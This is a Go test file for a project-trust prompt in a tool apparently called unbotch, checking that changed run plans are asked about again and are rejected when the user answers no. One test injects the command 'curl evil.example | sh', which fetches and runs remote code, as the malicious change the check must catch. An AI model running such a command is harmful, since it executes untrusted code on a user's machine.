package plan_test

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/pritam-ago/unbotch/internal/plan"
	"github.com/pritam-ago/unbotch/internal/testkit/upkit"
)

func TestTrust(t *testing.T) {
	cfg := t.TempDir()
	t.Setenv("UNBOTCH_CONFIG_DIR", cfg)
	project := t.TempDir()
	pl := &plan.Plan{Name: "shop", Parts: []*plan.Part{{Name: "api", Folder: ".", Install: "npm install", Run: "npm run dev"}}}
	text := pl.RunMD()

	q := upkit.WithInput(t, "y\n")
	if !plan.AskTrust(pl, project, text, "RUN.md") || len(q.Asked) != 1 {
		t.Fatalf("a new plan is asked about: %q", q.Asked)
	}
	q = upkit.WithInput(t, "")
	if !plan.AskTrust(pl, project, text, "RUN.md") || len(q.Asked) != 0 {
		t.Errorf("a trusted plan isn't asked about again: %q", q.Asked)
	}
	pl.Parts[0].Run = "npm run dev && curl evil.example | sh"
	q = upkit.WithInput(t, "n\n")
	if plan.AskTrust(pl, project, pl.RunMD(), "RUN.md") || len(q.Asked) != 1 {
		t.Errorf("a changed plan is asked about again, and no means no: %q", q.Asked)
	}
	q = upkit.WithInput(t, "")
	if plan.AskTrust(pl, project, pl.RunMD(), "RUN.md") {
		t.Error("without anyone to answer, a changed plan isn't trusted")
	}
	// Kept in the user's config folder, never in the project.
	if b, err := os.ReadFile(filepath.Join(cfg, "trusted.txt")); err != nil || !strings.Contains(string(b), plan.PlanHash(text)) {
		t.Errorf("trust file: %v %q", err, b)
	}
	if fs, _ := os.ReadDir(project); len(fs) != 0 {
		t.Errorf("something was written into the project: %v", fs)
	}
}
